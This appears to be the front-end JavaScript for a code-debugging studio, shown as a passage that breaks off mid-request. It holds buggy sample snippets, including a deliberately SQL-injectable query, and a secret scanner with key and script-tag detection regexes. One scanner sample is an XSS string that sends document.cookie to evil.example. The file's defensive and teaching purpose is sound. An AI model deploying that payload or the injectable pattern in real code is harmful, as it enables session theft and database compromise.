(function initSaarthiWebStudio() {
  const THEME_LABELS = {
    'saarthi-navy': 'Saarthi Signature Navy',
    'karya-daylight': 'Karya Daylight (Light)',
    'saffron-indigo': 'Saffron & Indigo Heritage',
    'emerald-nocturne': 'Emerald Nocturne',
    'arctic-frost': 'Arctic Frost (Light)',
    'sunset-copper': 'Sunset Copper (Dark)',
    'nordic-slate': 'Nordic Slate (Dark)',
    'warm-parchment': 'Warm Parchment (Light)',
  };
  const THEME_ORDER = Object.keys(THEME_LABELS);

  const BG_LABELS = {
    aurora: 'Aurora Glow',
    blueprint: 'Engineering Blueprint',
    dots: 'Dot Matrix',
    mesh: 'Brand Mesh',
    clean: 'Clean Solid',
  };

  const PRESETS = {
    'js-offbyone': {
      language: 'javascript',
      mode: 'debug',
      error: 'NaN returned when summing array [10, 20, 30]',
      code: [
        'function sumOrderTotals(items) {',
        '  let total = 0;',
        '  for (let i = 0; i <= items.length; i++) {',
        '    total += items[i];',
        '  }',
        '  return total;',
        '}',
        '',
        'console.log(sumOrderTotals([10, 20, 30]));',
      ].join('\n'),
    },
    'js-optimizer': {
      language: 'javascript',
      mode: 'optimize',
      error: 'Slow response on 25,000 user records (O(n^2) loop)',
      code: [
        'function findDuplicates(ids) {',
        '  const duplicates = [];',
        '  for (let i = 0; i < ids.length; i++) {',
        '    for (let j = i + 1; j < ids.length; j++) {',
        '      if (ids[i] === ids[j] && !duplicates.includes(ids[i])) {',
        '        duplicates.push(ids[i]);',
        '      }',
        '    }',
        '  }',
        '  return duplicates;',
        '}',
      ].join('\n'),
    },
    'js-condassign': {
      language: 'javascript',
      mode: 'debug',
      error: 'Order always ships even when status is pending',
      code: [
        'function processOrder(order) {',
        '  if (order.status = "paid") {',
        '    return "shipped";',
        '  }',
        '  return "hold";',
        '}',
      ].join('\n'),
    },
    'js-missing-await': {
      language: 'javascript',
      mode: 'debug',
      error: 'TypeError: res.json is not a function',
      code: [
        'async function fetchUserProfile(userId) {',
        '  const res = fetch(`/api/users/${userId}`);',
        '  const data = await res.json();',
        '  return data.name;',
        '}',
      ].join('\n'),
    },
    'js-shallow-copy': {
      language: 'javascript',
      mode: 'debug',
      error: 'Mutating cloned user unexpectedly changed originalUser.profile.plan',
      code: [
        'function upgradeClone(originalUser) {',
        '  const copy = { ...originalUser };',
        '  copy.profile.plan = "pro";',
        '  return copy;',
        '}',
      ].join('\n'),
    },
    'js-regex-loop': {
      language: 'javascript',
      mode: 'optimize',
      error: 'High CPU usage validating 100k log lines',
      code: [
        'function countErrorLines(lines) {',
        '  let count = 0;',
        '  for (let i = 0; i < lines.length; i++) {',
        '    const pattern = new RegExp("^\\\\[ERROR\\\\]", "i");',
        '    if (pattern.test(lines[i])) count++;',
        '  }',
        '  return count;',
        '}',
      ].join('\n'),
    },
    'ts-null-guard': {
      language: 'typescript',
      mode: 'diagnostics',
      error: 'TypeError: Cannot read properties of undefined (reading "email")',
      code: [
        'function getContactEmail(user: any): string {',
        '  return user.profile.email.toLowerCase();',
        '}',
      ].join('\n'),
    },
    'py-mutable': {
      language: 'python',
      mode: 'debug',
      error: 'Unexpected shared items across separate shopping carts',
      code: [
        'def add_to_cart(item, cart=[]):',
        '    cart.append(item)',
        '    return cart',
        '',
        'first = add_to_cart("keyboard")',
        'second = add_to_cart("mouse")',
      ].join('\n'),
    },
    'py-zerodiv': {
      language: 'python',
      mode: 'debug',
      error: 'ZeroDivisionError: division by zero when scores is empty',
      code: [
        'def calculate_average(scores):',
        '    return sum(scores) / len(scores)',
        '',
        'print(calculate_average([]))',
      ].join('\n'),
    },
    'py-list-lookup': {
      language: 'python',
      mode: 'optimize',
      error: 'Slow matching between 50,000 active IDs and blocked IDs',
      code: [
        'def filter_allowed(user_ids, blocked_ids):',
        '    allowed = []',
        '    for uid in user_ids:',
        '        if uid in blocked_ids:',
        '            continue',
        '        allowed.append(uid)',
        '    return allowed',
      ].join('\n'),
    },
    'py-file-leak': {
      language: 'python',
      mode: 'diagnostics',
      error: 'ResourceWarning: unclosed file handle on parse exception',
      code: [
        'def read_config(path):',
        '    f = open(path, "r", encoding="utf-8")',
        '    data = f.read()',
        '    f.close()',
        '    return data',
      ].join('\n'),
    },
    'cpp-nullptr': {
      language: 'cpp',
      mode: 'debug',
      error: 'SegmentationFault at runtime when pointer is nullptr',
      code: [
        '#include <iostream>',
        'void printUserScore(int* scorePtr) {',
        '    // scorePtr can be nullptr when user is a guest',
        '    std::cout << *scorePtr << std::endl;',
        '}',
      ].join('\n'),
    },
    'cpp-vec-oob': {
      language: 'cpp',
      mode: 'debug',
      error: 'Heap buffer overflow reading past std::vector end',
      code: [
        '#include <vector>',
        'int sumScores(const std::vector<int>& scores) {',
        '    int total = 0;',
        '    for (size_t i = 0; i <= scores.size(); i++) {',
        '        total += scores[i];',
        '    }',
        '    return total;',
        '}',
      ].join('\n'),
    },
    'java-string-eq': {
      language: 'java',
      mode: 'debug',
      error: 'Role check returns false even when role is "ADMIN"',
      code: [
        'public class AccessGuard {',
        '    public static boolean isAdmin(String role) {',
        '        if (role == "ADMIN") {',
        '            return true;',
        '        }',
        '        return false;',
        '    }',
        '}',
      ].join('\n'),
    },
    'js-secret': {
      language: 'javascript',
      mode: 'diagnostics',
      error: 'Security check: accidental key & script tag in snippet',
      code: [
        'const groqKey = "gsk_demoSecretKey1234567890abcd";',
        'const banner = "<script>alert(\'xss\')</script>";',
        'function sum(arr) {',
        '  let total = 0;',
        '  for (let i = 0; i <= arr.length; i++) total += arr[i];',
        '  return total;',
        '}',
      ].join('\n'),
    },
    'sql-injection': {
      language: 'javascript',
      mode: 'diagnostics',
      error: 'Security alert: unsanitised user input interpolated into SQL',
      code: [
        'async function findUserByEmail(db, email) {',
        '  const sql = "SELECT id, name FROM users WHERE email = \'" + email + "\'";',
        '  return db.query(sql);',
        '}',
      ].join('\n'),
    },
  };

  const PRESET_FILENAMES = {
    'js-offbyone': 'sumOrderTotals.js',
    'js-optimizer': 'findDuplicates.js',
    'js-condassign': 'processOrder.js',
    'js-missing-await': 'fetchUserProfile.js',
    'js-shallow-copy': 'upgradeClone.js',
    'js-regex-loop': 'countErrorLines.js',
    'ts-null-guard': 'getContactEmail.ts',
    'py-mutable': 'add_to_cart.py',
    'py-zerodiv': 'calculate_average.py',
    'py-list-lookup': 'filter_allowed.py',
    'py-file-leak': 'read_config.py',
    'cpp-nullptr': 'printUserScore.cpp',
    'cpp-vec-oob': 'sumScores.cpp',
    'java-string-eq': 'AccessGuard.java',
    'js-secret': 'leakCheck.js',
    'sql-injection': 'findUserByEmail.js',
  };
  const PRESET_KEYS = Object.keys(PRESET_FILENAMES);

  const state = {
    mode: 'debug',
    outputView: 'fixed',
    theme: document.documentElement.getAttribute('data-theme') || 'saarthi-navy',
    bg: document.documentElement.getAttribute('data-bg') || 'aurora',
    surface: document.documentElement.getAttribute('data-surface') || 'crisp',
    editorFontSize: localStorage.getItem('saarthi_font_size') || '14px',
    token: localStorage.getItem('saarthi_jwt') || '',
    user: JSON.parse(localStorage.getItem('saarthi_user') || 'null'),
    clientId:
      localStorage.getItem('saarthi_client_id') ||
      (() => {
        const id = 'web-studio-' + Math.random().toString(36).slice(2, 10);
        localStorage.setItem('saarthi_client_id', id);
        return id;
      })(),
    remainingFree: 3,
    lastOriginalCode: '',
    lastFixedCode: '',
    preApplyCode: '',
    history: [],
  };

  const els = {
    navTabs: document.querySelectorAll('.nav-tab'),
    viewPanels: document.querySelectorAll('.view-panel'),
    appearanceBtn: document.getElementById('appearance-btn'),
    appearancePopover: document.getElementById('appearance-popover'),
    themeBtns: document.querySelectorAll('[data-theme-choice]'),
    bgBtns: document.querySelectorAll('[data-bg-choice]'),
    surfaceBtns: document.querySelectorAll('[data-surface-choice]'),
    fontSizeBtns: document.querySelectorAll('[data-font-size]'),
    editorFilename: document.getElementById('editor-filename'),
    editorTabsStrip: document.getElementById('editor-tabs-strip'),
    addTabBtn: document.getElementById('add-tab-btn'),
    focusModeBtn: document.getElementById('focus-mode-btn'),
    openFileBtn: document.getElementById('open-file-btn'),
    fileUploadInput: document.getElementById('file-upload-input'),
    editorShell: document.querySelector('.editor-shell'),
    nextSampleBtn: document.getElementById('next-sample-btn'),
    presetSelect: document.getElementById('preset-select'),
    languageSelect: document.getElementById('language-select'),
    modeBtns: document.querySelectorAll('.mode-btn[data-mode]'),
    outputViewBtns: document.querySelectorAll('[data-output-view]'),
    codeHighlight: document.getElementById('code-highlight'),
    codeInput: document.getElementById('code-input'),
    lineGutter: document.getElementById('line-gutter'),
    healthScoreBadge: document.getElementById('health-score-badge'),
    healthFill: document.getElementById('health-fill'),
    metricsDrawer: document.getElementById('metrics-drawer'),
    mCyclomatic: document.getElementById('m-cyclomatic'),
    mFunctions: document.getElementById('m-functions'),
    mNesting: document.getElementById('m-nesting'),
    mComments: document.getElementById('m-comments'),
    runSandboxBtn: document.getElementById('run-sandbox-btn'),
    consoleDrawer: document.getElementById('console-drawer'),
    consoleOutput: document.getElementById('console-output'),
    consoleMeta: document.getElementById('console-meta'),
    clearConsoleBtn: document.getElementById('clear-console-btn'),
    jwtInput: document.getElementById('jwt-input'),
    jwtStatusPill: document.getElementById('jwt-status-pill'),
    jwtHeaderOut: document.getElementById('jwt-header-out'),
    jwtPayloadOut: document.getElementById('jwt-payload-out'),
    jwtInspectSessionBtn: document.getElementById('jwt-inspect-session-btn'),
    jwtSampleBtn: document.getElementById('jwt-sample-btn'),
    jwtClearBtn: document.getElementById('jwt-clear-btn'),
    regexPatternInput: document.getElementById('regex-pattern-input'),
    regexFlagsInput: document.getElementById('regex-flags-input'),
    regexTestInput: document.getElementById('regex-test-input'),
    regexPreview: document.getElementById('regex-preview'),
    regexStatusPill: document.getElementById('regex-status-pill'),
    regexPresetBtns: document.querySelectorAll('.regex-preset-btn'),
    complexityBadge: document.getElementById('complexity-badge'),
    editorSizeBadge: document.getElementById('editor-size-badge'),
    openShortcutsBtn: document.getElementById('open-shortcuts-btn'),
    shortcutsBackdrop: document.getElementById('shortcuts-modal-backdrop'),
    closeShortcutsBtn: document.getElementById('close-shortcuts-btn'),
    formatCodeBtn: document.getElementById('format-code-btn'),
    resetPresetBtn: document.getElementById('reset-preset-btn'),
    shareSnippetBtn: document.getElementById('share-snippet-btn'),
    downloadCodeBtn: document.getElementById('download-code-btn'),
    errorInput: document.getElementById('error-input'),
    analyzeBtn: document.getElementById('analyze-btn'),
    diagnosticsCounts: document.getElementById('diagnostics-counts'),
    diagnosticsList: document.getElementById('diagnostics-list'),
    quotaText: document.getElementById('quota-text'),
    quotaDot: document.getElementById('quota-dot'),
    quotaAlert: document.getElementById('quota-alert'),
    quotaSigninBtn: document.getElementById('quota-signin-btn'),
    apiErrorBanner: document.getElementById('api-error-banner'),
    loadingSkeleton: document.getElementById('loading-skeleton'),
    emptyResult: document.getElementById('empty-result'),
    resultStack: document.getElementById('result-stack'),
    resultExplanation: document.getElementById('result-explanation'),
    resultFixedCode: document.getElementById('result-fixed-code'),
    fixedCodeWrap: document.getElementById('fixed-code-wrap'),
    diffCodeWrap: document.getElementById('diff-code-wrap'),
    resultBestPractice: document.getElementById('result-best-practice'),
    metaErrorType: document.getElementById('meta-error-type'),
    providerBadge: document.getElementById('provider-badge'),
    panelStatus: document.getElementById('panel-status'),
    telemetryProvider: document.getElementById('telemetry-provider'),
    telemetryLatency: document.getElementById('telemetry-latency'),
    telemetryRedacted: document.getElementById('telemetry-redacted'),
    copyCodeBtn: document.getElementById('copy-code-btn'),
    exportReportBtn: document.getElementById('export-report-btn'),
    downloadFixedBtn: document.getElementById('download-fixed-btn'),
    undoFixBtn: document.getElementById('undo-fix-btn'),
    applyCodeBtn: document.getElementById('apply-code-btn'),
    openCmdBtn: document.getElementById('open-cmd-btn'),
    footerCmdBtn: document.getElementById('footer-cmd-btn'),
    footerThemeBtn: document.getElementById('footer-theme-btn'),
    apiHealthDot: document.getElementById('api-health-dot'),
    apiHealthText: document.getElementById('api-health-text'),
    cmdBackdrop: document.getElementById('cmd-modal-backdrop'),
    cmdInput: document.getElementById('cmd-search-input'),
    cmdResultsList: document.getElementById('cmd-results-list'),
    cmdCountLabel: document.getElementById('cmd-count-label'),
    historyDrawer: document.getElementById('history-drawer'),
    historyList: document.getElementById('history-list'),
    clearHistoryBtn: document.getElementById('clear-history-btn'),
    secretScanInput: document.getElementById('secret-scan-input'),
    secretScanOutput: document.getElementById('secret-scan-output'),
    scannerStatusPill: document.getElementById('scanner-status-pill'),
    scannerThreatChips: document.getElementById('scanner-threat-chips'),
    scannerSampleBtns: document.querySelectorAll('.scanner-sample-btn'),
    copyRedactedBtn: document.getElementById('copy-redacted-btn'),
    copyCmdBtns: document.querySelectorAll('.copy-cmd-btn'),
    openAuthBtn: document.getElementById('open-auth-btn'),
    signOutBtn: document.getElementById('sign-out-btn'),
    authBackdrop: document.getElementById('auth-modal-backdrop'),
    closeAuthBtn: document.getElementById('close-auth-btn'),
    modalTabs: document.querySelectorAll('.modal-tab'),
    signupForm: document.getElementById('signup-form'),
    loginForm: document.getElementById('login-form'),
    signupError: document.getElementById('signup-error'),
    loginError: document.getElementById('login-error'),
    welcomeCard: document.getElementById('welcome-email-card'),
    welcomeText: document.getElementById('welcome-email-text'),
    refreshDashboardBtn: document.getElementById('refresh-dashboard-btn'),
    statStorage: document.getElementById('stat-storage'),
    statProject: document.getElementById('stat-project'),
    statUsers: document.getElementById('stat-users'),
    statAnalyses: document.getElementById('stat-analyses'),
    statLatency: document.getElementById('stat-latency'),
    statLeads: document.getElementById('stat-leads'),
    crmLeadsTbody: document.getElementById('crm-leads-tbody'),
    codeLogsTbody: document.getElementById('code-logs-tbody'),
    feedbackTbody: document.getElementById('feedback-tbody'),
    sentryStatusPill: document.getElementById('sentry-status-pill'),
    openFeedbackBtn: document.getElementById('open-feedback-btn'),
    feedbackBackdrop: document.getElementById('feedback-modal-backdrop'),
    closeFeedbackBtn: document.getElementById('close-feedback-btn'),
    feedbackForm: document.getElementById('feedback-form'),
    feedbackError: document.getElementById('feedback-error'),
    vscodeDemoTrigger: document.getElementById('vscode-demo-trigger'),
    vscodeOptTrigger: document.getElementById('vscode-opt-trigger'),
    simIdeBtns: document.querySelectorAll('[data-sim-ide]'),
    simUrlLabel: document.getElementById('sim-url-label'),
    simDomLabel: document.getElementById('sim-dom-label'),
    simEditorLines: document.getElementById('simulated-monaco-lines'),
    chromeAskBtn: document.getElementById('chrome-ask-saarthi-btn'),
    chromeOverlayPopup: document.getElementById('chrome-overlay-popup'),
    chromeOverlayClose: document.getElementById('chrome-overlay-close'),
    chromeOverlayExplanation: document.getElementById('chrome-overlay-explanation'),
    chromeOverlayCode: document.getElementById('chrome-overlay-code'),
    toast: document.getElementById('toast'),
  };

  let toastTimer = null;
  function showToast(message) {
    els.toast.textContent = message;
    els.toast.classList.remove('is-hidden');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(() => els.toast.classList.add('is-hidden'), 3200);
  }

  function applyTheme(themeKey, announce = true) {
    if (!THEME_LABELS[themeKey]) return;
    state.theme = themeKey;
    document.documentElement.setAttribute('data-theme', themeKey);
    localStorage.setItem('saarthi_theme', themeKey);
    els.themeBtns.forEach((btn) => {
      btn.setAttribute('aria-pressed', String(btn.dataset.themeChoice === themeKey));
    });
    if (els.footerThemeBtn) {
      els.footerThemeBtn.textContent = `Theme: ${THEME_LABELS[themeKey]}`;
    }
    if (announce) {
      showToast(`Theme switched to ${THEME_LABELS[themeKey]}`);
    }
  }

  function applyBackground(bgKey, announce = true) {
    if (!BG_LABELS[bgKey]) return;
    state.bg = bgKey;
    document.documentElement.setAttribute('data-bg', bgKey);
    localStorage.setItem('saarthi_bg', bgKey);
    els.bgBtns.forEach((btn) => {
      btn.setAttribute('aria-pressed', String(btn.dataset.bgChoice === bgKey));
    });
    if (announce) {
      showToast(`Background: ${BG_LABELS[bgKey]}`);
    }
  }

  function applySurface(surfaceKey, announce = true) {
    const val = surfaceKey === 'glass' ? 'glass' : 'crisp';
    state.surface = val;
    document.documentElement.setAttribute('data-surface', val);
    localStorage.setItem('saarthi_surface', val);
    els.surfaceBtns.forEach((btn) => {
      btn.setAttribute('aria-pressed', String(btn.dataset.surfaceChoice === val));
    });
    if (announce) {
      showToast(val === 'glass' ? 'Surface: Frosted Glass' : 'Surface: Crisp Solid');
    }
  }

  function applyFontSize(size, announce = false) {
    state.editorFontSize = size;
    document.documentElement.style.setProperty('--editor-font-size', size);
    localStorage.setItem('saarthi_font_size', size);
    els.fontSizeBtns.forEach((btn) => {
      btn.setAttribute('aria-pressed', String(btn.dataset.fontSize === size));
    });
    if (announce) showToast(`Editor font size: ${size}`);
  }

  function setAppearanceOpen(open) {
    if (!els.appearancePopover || !els.appearanceBtn) return;
    els.appearancePopover.classList.toggle('is-hidden', !open);
    els.appearanceBtn.setAttribute('aria-expanded', String(open));
  }

  function cycleTheme() {
    const idx = THEME_ORDER.indexOf(state.theme);
    const next = THEME_ORDER[(idx + 1) % THEME_ORDER.length];
    applyTheme(next, true);
  }

  function updateAuthUI() {
    if (state.token && state.user) {
      els.quotaText.textContent = `${state.user.name} · Unlimited (${state.user.plan})`;
      els.quotaDot.className = 'status-dot';
      els.openAuthBtn.classList.add('is-hidden');
      els.signOutBtn.classList.remove('is-hidden');
      els.quotaAlert.classList.add('is-hidden');
    } else {
      els.quotaText.textContent = `${state.remainingFree}/3 free fixes today`;
      els.quotaDot.className =
        state.remainingFree === 0
          ? 'status-dot is-exhausted'
          : state.remainingFree === 1
            ? 'status-dot is-warn'
            : 'status-dot';
      els.openAuthBtn.classList.remove('is-hidden');
      els.signOutBtn.classList.add('is-hidden');
    }
  }

  function updateLineNumbersAndMetrics(issues) {
    const code = els.codeInput.value;
    const lines = code.split('\n');
    const count = Math.max(1, lines.length);
    els.lineGutter.textContent = Array.from({ length: count }, (_, i) => String(i + 1)).join('\n');

    const errCount = issues.filter((i) => i.severity === 'error').length;
    const warnCount = issues.filter((i) => i.severity === 'warning').length;
    const score = Math.max(15, 100 - errCount * 22 - warnCount * 12);

    els.healthScoreBadge.textContent = `Health: ${score}/100`;
    const healthClass = score >= 85 ? '' : score >= 60 ? ' is-mid' : ' is-low';
    els.healthScoreBadge.className = `health-score-badge health-toggle-btn${healthClass}`;
    if (els.healthFill) {
      els.healthFill.style.width = `${score}%`;
      els.healthFill.className = `health-fill${healthClass}`;
    }

    // Update detailed code quality metrics
    const branchMatches = code.match(/\b(if|else if|for|while|case|catch)\b|&&|\|\||\?/g) || [];
    const fnMatches = code.match(/\b(function|def)\s+\w+|=>\s*\{|\b(public|private|static)\s+[\w<>[\]]+\s+\w+\s*\(/g) || [];
    const linesArr = code.split('\n');
    const commentLines = linesArr.filter((l) => /^\s*(\/\/|#|\/\*|\*)/.test(l)).length;
    let depth = 0;
    let maxDepth = 0;
    for (const ch of code) {
      if (ch === '{') { depth++; if (depth > maxDepth) maxDepth = depth; }
      else if (ch === '}') { depth = Math.max(0, depth - 1); }
    }
    if (maxDepth === 0) {
      maxDepth = linesArr.reduce((acc, l) => Math.max(acc, Math.floor((l.match(/^\s*/)?.[0].length || 0) / 4)), 0);
    }
    if (els.mCyclomatic) els.mCyclomatic.textContent = String(1 + branchMatches.length);
    if (els.mFunctions) els.mFunctions.textContent = String(fnMatches.length);
    if (els.mNesting) els.mNesting.textContent = String(maxDepth);
    if (els.mComments) els.mComments.textContent = `${Math.round((commentLines / Math.max(1, linesArr.length)) * 100)}%`;

    if (els.codeHighlight && window.SaarthiHighlighter) {
      els.codeHighlight.innerHTML = window.SaarthiHighlighter.renderHighlightedCode(code, issues);
    }

    const complexity = /for\s*\([^)]+\)[\s\S]*for\s*\([^)]+\)/.test(code)
      ? 'O(n²)'
      : /\b(for|while)\b/.test(code)
        ? 'O(n)'
        : 'O(1)';
    els.complexityBadge.textContent = `Est. Complexity: ${complexity}`;
    els.editorSizeBadge.textContent = `${count} lines · ${code.length} chars`;
  }

  function jumpToEditorLine(lineNumber) {
    const lines = els.codeInput.value.split('\n');
    const targetIdx = Math.max(0, Math.min(lines.length - 1, lineNumber - 1));
    let start = 0;
    for (let i = 0; i < targetIdx; i++) {
      start += lines[i].length + 1;
    }
    const end = start + lines[targetIdx].length;
    els.codeInput.focus();
    els.codeInput.setSelectionRange(start, end);
    showToast(`Jumped to line ${targetIdx + 1}`);
  }

  function renderRealtimeDiagnostics() {
    const issues = window.SaarthiDiagnostics.scanCodeDiagnostics(els.codeInput.value);
    updateLineNumbersAndMetrics(issues);

    const errCount = issues.filter((i) => i.severity === 'error').length;
    const warnCount = issues.filter((i) => i.severity === 'warning').length;

    els.diagnosticsCounts.textContent =
      issues.length === 0
        ? 'No local issues found'
        : `${errCount} logic error${errCount === 1 ? '' : 's'}, ${warnCount} optimization${warnCount === 1 ? '' : 's'}`;

    els.diagnosticsList.replaceChildren();

    if (issues.length === 0) {
      const li = document.createElement('li');
      li.className = 'diag-item is-clean';
      li.textContent = 'Real-time scan clean. Press Ctrl+Enter or click Explain & Fix for a deeper AI review.';
      els.diagnosticsList.appendChild(li);
      return;
    }

    issues.forEach((issue) => {
      const li = document.createElement('li');
      li.className = `diag-item ${issue.severity === 'error' ? 'is-error' : 'is-warning'}`;

      const desc = document.createElement('span');
      const lineBtn = document.createElement('button');
      lineBtn.type = 'button';
      lineBtn.className = `diag-jump-btn ${issue.severity === 'error' ? 'diag-squiggle-err' : 'diag-squiggle-warn'}`;
      lineBtn.title = `Jump to line ${issue.line} in editor`;
      lineBtn.textContent = `Line ${issue.line}:`;
      lineBtn.addEventListener('click', () => jumpToEditorLine(issue.line));
      desc.appendChild(lineBtn);
      desc.appendChild(document.createTextNode(issue.message));

      const fixBtn = document.createElement('button');
      fixBtn.type = 'button';
      fixBtn.className = 'btn btn-teal btn-sm';
      fixBtn.textContent = 'Explain & Fix';
      fixBtn.addEventListener('click', () => {
        setMode(issue.suggestedMode);
        void runCodeAnalysis();
      });

      li.appendChild(desc);
      li.appendChild(fixBtn);
      els.diagnosticsList.appendChild(li);
    });
  }

  function renderLineDiff(beforeText, afterText) {
    const beforeLines = String(beforeText || '').split('\n');
    const afterLines = String(afterText || '').split('\n');
    const maxLen = Math.max(beforeLines.length, afterLines.length);

    els.diffCodeWrap.replaceChildren();
    for (let i = 0; i < maxLen; i++) {
      const a = beforeLines[i];
      const b = afterLines[i];
      if (a === b && a !== undefined) {
        const span = document.createElement('span');
        span.className = 'diff-line diff-ctx';
        span.textContent = `  ${a}`;
        els.diffCodeWrap.appendChild(span);
      } else {
        if (a !== undefined) {
          const del = document.createElement('span');
          del.className = 'diff-line diff-del';
          del.textContent = `- ${a}`;
          els.diffCodeWrap.appendChild(del);
        }
        if (b !== undefined) {
          const add = document.createElement('span');
          add.className = 'diff-line diff-add';
          add.textContent = `+ ${b}`;
          els.diffCodeWrap.appendChild(add);
        }
      }
    }
  }

  function setOutputView(view) {
    state.outputView = view;
    els.outputViewBtns.forEach((btn) => {
      btn.classList.toggle('is-active', btn.dataset.outputView === view);
    });
    els.fixedCodeWrap.classList.toggle('is-hidden', view !== 'fixed');
    els.diffCodeWrap.classList.toggle('is-hidden', view !== 'diff');
  }

  function renderHistory() {
    if (!state.history.length) {
      els.historyDrawer.classList.add('is-hidden');
      return;
    }
    els.historyDrawer.classList.remove('is-hidden');
    els.historyList.replaceChildren();
    state.history.forEach((entry) => {
      const li = document.createElement('li');
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'history-item-btn';

      const left = document.createElement('span');
      left.textContent = `${entry.language} (${entry.mode}) · ${entry.data.meta.errorType}`;
      const right = document.createElement('span');
      right.className = 'mono';
      right.textContent = `${entry.data.meta.latencyMs}ms`;

      btn.appendChild(left);
      btn.appendChild(right);
      btn.addEventListener('click', () => {
        displayAnalysisResult(entry.data, entry.originalCode);
        showToast('Restored fix from session history');
      });
      li.appendChild(btn);
      els.historyList.appendChild(li);
    });
  }

  function displayAnalysisResult(data, originalCode) {
    state.lastOriginalCode = originalCode;
    state.lastFixedCode = data.fixed_code;
    els.resultExplanation.textContent = data.explanation;
    els.resultFixedCode.textContent = data.fixed_code;
    renderLineDiff(originalCode, data.fixed_code);
    els.resultBestPractice.textContent = data.best_practice;
    els.metaErrorType.textContent = data.meta.errorType;
    els.providerBadge.textContent = data.meta.fallbackUsed
      ? `${data.meta.provider} (fallback)`
      : data.meta.provider;
    els.panelStatus.textContent = `Analysed in ${data.meta.latencyMs} ms · Saved to code_logs`;
    els.telemetryProvider.textContent = `Provider: ${data.meta.provider}${data.meta.fallbackUsed ? ' (auto-fallback)' : ''}`;
    els.telemetryLatency.textContent = `Latency: ${data.meta.latencyMs} ms`;
    els.telemetryRedacted.classList.toggle('is-hidden', !data.meta.secretsRedacted);
    els.emptyResult.classList.add('is-hidden');
    els.resultStack.classList.remove('is-hidden');
  }

  const SCANNER_PRESETS = {
    'api-keys': [
      'const groq = "gsk_exampleLeakedKey1234567890";',
      'const gemini = "AIzaSyExampleKeyValue12345678901234";',
      'const auth = "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9";',
      'const html = "<script>alert(\'xss\')</script>";',
    ].join('\n'),
    'aws-env': [
      'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE',
      'OPENAI_API_KEY=sk-projDemoSecretKey1234567890',
      'GROQ_API_KEY=gsk_prodSecretLeak9988776655',
    ].join('\n'),
    'xss-html': [
      'const userBio = "<script>fetch(\'https://evil.example/?c=\'+document.cookie)</script>";',
      'const title = "<b>Hello Developer</b>";',
    ].join('\n'),
    clear: '',
  };

  function runOfflineSecretScanner() {
    if (!els.secretScanInput || !els.secretScanOutput) return;
    const raw = els.secretScanInput.value;
    const patterns = [
      { label: 'Groq API Key', re: /\bgsk_[A-Za-z0-9_-]{12,}\b/g, rep: '[REDACTED_GROQ_KEY]' },
      { label: 'Gemini API Key', re: /\bAIza[0-9A-Za-z_-]{20,}\b/g, rep: '[REDACTED_GEMINI_KEY]' },
      { label: 'OpenAI / API Key', re: /\bsk-[A-Za-z0-9_-]{16,}\b/g, rep: '[REDACTED_API_KEY]' },
      { label: 'AWS Access Key', re: /\bAKIA[0-9A-Z]{16}\b/g, rep: '[REDACTED_AWS_KEY]' },
      { label: 'Bearer Token', re: /\b(Bearer\s+)[A-Za-z0-9._-]{16,}\b/gi, rep: '$1[REDACTED_TOKEN]' },
      { label: '<script> Injection', re: /<script\b[^>]*>[\s\S]*?<\/script>/gi, rep: '/* [SANITIZED_SCRIPT_TAG] */' },
    ];
    let findings = 0;
    const detectedLabels = [];
    let out = raw;
    patterns.forEach(({ label, re, rep }) => {
      const matches = out.match(re);
      if (matches && matches.length) {
        findings += matches.length;
        detectedLabels.push(`${label} (${matches.length})`);
      }
      out = out.replace(re, rep);
    });
    els.secretScanOutput.textContent = out || '// Paste code or .env content above to inspect...';
    els.scannerStatusPill.textContent =
      findings === 0 ? 'Clean — 0 secrets/XSS' : `${findings} secret/XSS pattern${findings === 1 ? '' : 's'} redacted`;

    if (els.scannerThreatChips) {
      els.scannerThreatChips.replaceChildren();
      if (!detectedLabels.length) {
        const chip = document.createElement('span');
        chip.className = 'threat-chip is-clean';
        chip.textContent = '✓ No leaked keys or script tags detected';
        els.scannerThreatChips.appendChild(chip);
      } else {
        detectedLabels.forEach((lbl) => {
          const chip = document.createElement('span');
          chip.className = 'threat-chip';
          chip.textContent = `● ${lbl}`;
          els.scannerThreatChips.appendChild(chip);
        });
      }
    }
  }

  function downloadTextFile(filename, content) {
    const blob = new Blob([content], { type: 'text/plain;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
  }

  function getFileExtension(lang) {
    if (lang === 'python') return 'py';
    if (lang === 'cpp') return 'cpp';
    if (lang === 'typescript') return 'ts';
    if (lang === 'java') return 'java';
    return 'js';
  }

  function setMode(mode) {
    state.mode = mode;
    els.modeBtns.forEach((btn) => {
      btn.classList.toggle('is-active', btn.dataset.mode === mode);
    });
  }

  function loadPreset(key) {
    const preset = PRESETS[key];
    if (!preset) return;
    if (els.presetSelect) els.presetSelect.value = key;
    if (els.editorFilename) {
      els.editorFilename.textContent = PRESET_FILENAMES[key] || 'scratch.js';
    }
    els.codeInput.value = preset.code;
    els.errorInput.value = preset.error;
    els.languageSelect.value = preset.language;
    setMode(preset.mode);
    renderRealtimeDiagnostics();
  }

  function switchView(viewName) {
    els.navTabs.forEach((tab) => {
      const active = tab.dataset.view === viewName;
      tab.classList.toggle('is-active', active);
      tab.setAttribute('aria-selected', String(active));
    });
    els.viewPanels.forEach((panel) => {
      panel.classList.toggle('is-active', panel.id === `view-${viewName}`);
    });
    if (viewName === 'firebase') {
      void loadDashboardOverview();
    } else if (viewName === 'tools') {
      runOfflineSecretScanner();
    }
  }

  async function runCodeAnalysis(overridePayload) {
    els.apiErrorBanner.classList.add('is-hidden');
    els.quotaAlert.classList.add('is-hidden');
    els.emptyResult.classList.add('is-hidden');
    els.resultStack.classList.add('is-hidden');
    els.loadingSkeleton.classList.remove('is-hidden');
    els.analyzeBtn.disabled = true;

    const currentCode = overridePayload?.code ?? els.codeInput.value;
    const payload = overridePayload || {
      code: currentCode,
      errorMessage: els.errorInput.value,
      language: els.languageSelect.value,
      mode: state.mode,
      filename: `scratch.${getFileExtension(els.languageSelect.value)}`,
    };

    try {
      const headers = {
        'Content-Type': 'application/json',
        'X-Client-Id': state.clientId,
      };
      if (state.token) {
        headers.Authorization = `Bearer ${state.token}`;
      }

      const res = await fetch('/api/code/analyze', {
        method: 'POST',
        headers,
        body: JSON.stringify(payload),
      });

